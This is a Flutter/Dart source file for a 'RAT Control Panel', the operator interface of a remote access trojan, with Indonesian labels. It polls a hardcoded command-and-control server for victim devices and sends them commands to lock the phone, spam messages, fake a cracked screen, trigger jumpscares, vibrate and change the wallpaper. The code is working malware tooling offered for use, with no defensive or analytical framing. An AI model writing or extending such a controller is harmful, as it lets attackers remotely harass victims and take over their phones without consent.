import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'dart:convert';
import 'dart:async';

class RatScreen extends StatefulWidget {
  const RatScreen({super.key});

  @override
  State<RatScreen> createState() => _RatScreenState();
}

class _RatScreenState extends State<RatScreen> {
  final String c2Url = 'http://192.168.11.116:3000'; 
  
  String _selectedDevice = 'Menunggu Target...';
  List<String> _devices = [];
  Timer? _fetchTimer;
  
  Map<String, bool> _states = {
    'jumpscare': false, 'flash': false, 'crack': false, 'lock': false,
    'vibrate': false, 'spam': false, 'call': false, 'wallpaper': false
  };

  @override
  void initState() {
    super.initState();
    _fetchDevices();
    _fetchTimer = Timer.periodic(const Duration(seconds: 5), (_) => _fetchDevices());
  }

  Future<void> _fetchDevices() async {
    try {
      final response = await http.get(Uri.parse('$c2Url/devices'));
      if (response.statusCode == 200) {
        final List data = jsonDecode(response.body);
        setState(() {
          _devices = data.map((d) => d['id'].toString()).toList();
          if (_devices.isNotEmpty && !_devices.contains(_selectedDevice)) {
            _selectedDevice = _devices.first;
          }
        });
      }
    } catch (e) {}
  }

  void _sendCommand(String action) async {
    if (_selectedDevice == 'Menunggu Target...') return;
    
    bool newState = !(_states[action] ?? false);
    setState(() => _states[action] = newState);

    ScaffoldMessenger.of(context).showSnackBar(SnackBar(
      content: Text('Mengirim $action: ${newState ? "ON" : "OFF"} ke $_selectedDevice'),
      duration: const Duration(seconds: 1),
    ));

    try {
      await http.post(
        Uri.parse('$c2Url/command'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({
          'target_id': _selectedDevice,
          'action': action,
          'state': newState
        }),
      );
    } catch (e) {}
  }

  @override
  void dispose() {
    _fetchTimer?.cancel();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: const Color(0xFF1E1E1E),
      appBar: AppBar(
        title: const Text('RAT Control Panel', style: TextStyle(color: Colors.white)),
        backgroundColor: Colors.black,
        iconTheme: const IconThemeData(color: Colors.white),
      ),
      body: Column(
        children: [
          Container(
            padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
            color: Colors.black87,
            child: Row(
              children: [
                const Icon(Icons.devices, color: Colors.greenAccent, size: 20),
                const SizedBox(width: 12),
                Expanded(
                  child: DropdownButtonHideUnderline(
                    child: DropdownButton<String>(
                      value: _selectedDevice,
                      dropdownColor: Colors.grey[900],
                      icon: const Icon(Icons.arrow_drop_down, color: Colors.white),
                      style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 14),
                      isExpanded: true,
                      items: _devices.isEmpty 
                        ? [const DropdownMenuItem(value: 'Menunggu Target...', child: Text('Menunggu Target...'))]
                        : _devices.map((String value) {
                            return DropdownMenuItem<String>(value: value, child: Text(value));
                          }).toList(),
                      onChanged: (newValue) => setState(() => _selectedDevice = newValue!),
                    ),
                  ),
                ),
              ],
            ),
          ),
          
          Expanded(
            child: GridView.count(
              padding: const EdgeInsets.all(16),
              crossAxisCount: 2,
              crossAxisSpacing: 16,
              mainAxisSpacing: 16,
              children: [
                _buildBtn('Jump Scare', Icons.face, Colors.red, _states['jumpscare']!, () => _sendCommand('jumpscare')),
                _buildBtn('Call Log', Icons.phone_callback, Colors.blue, _states['call']!, () => _sendCommand('call')),
                _buildBtn('Spam Virus', Icons.sms, Colors.orange, _states['spam']!, () => _sendCommand('spam')),
                _buildBtn('Flash', Icons.flash_on, Colors.yellow[700]!, _states['flash']!, () => _sendCommand('flash')),
                _buildBtn('Stuck/Vibrate', Icons.touch_app, Colors.purple, _states['vibrate']!, () => _sendCommand('vibrate')),
                _buildBtn('Crack Screen', Icons.broken_image, Colors.grey, _states['crack']!, () => _sendCommand('crack')),
                _buildBtn('Kedip', Icons.light_mode, Colors.amber, _states['flash']!, () => _sendCommand('flash')),
                _buildBtn('Lock HP', Icons.lock, Colors.red[900]!, _states['lock']!, () => _sendCommand('lock')),
                _buildBtn('Walpaper', Icons.wallpaper, Colors.green, _states['wallpaper']!, () => _sendCommand('wallpaper')),
              ],
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildBtn(String title, IconData icon, Color color, bool isActive, VoidCallback onTap) {
    return GestureDetector(
      onTap: onTap,
      child: Container(
        decoration: BoxDecoration(
          color: isActive ? color.withOpacity(0.2) : Colors.black54,
          borderRadius: BorderRadius.circular(16),
          border: Border.all(color: isActive ? Colors.white : color, width: 2),
        ),
        child: Column(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            Icon(icon, size: 40, color: isActive ? Colors.white : color),
            const SizedBox(height: 12),
            Text(title, textAlign: TextAlign.center, style: TextStyle(color: isActive ? Colors.white : Colors.white70, fontWeight: FontWeight.bold, fontSize: 14)),
            const SizedBox(height: 4),
            Text(isActive ? 'ON' : 'OFF', style: TextStyle(color: isActive ? Colors.greenAccent : Colors.grey, fontWeight: FontWeight.bold, fontSize: 12)),
          ],
        ),
      ),
    );
  }
}
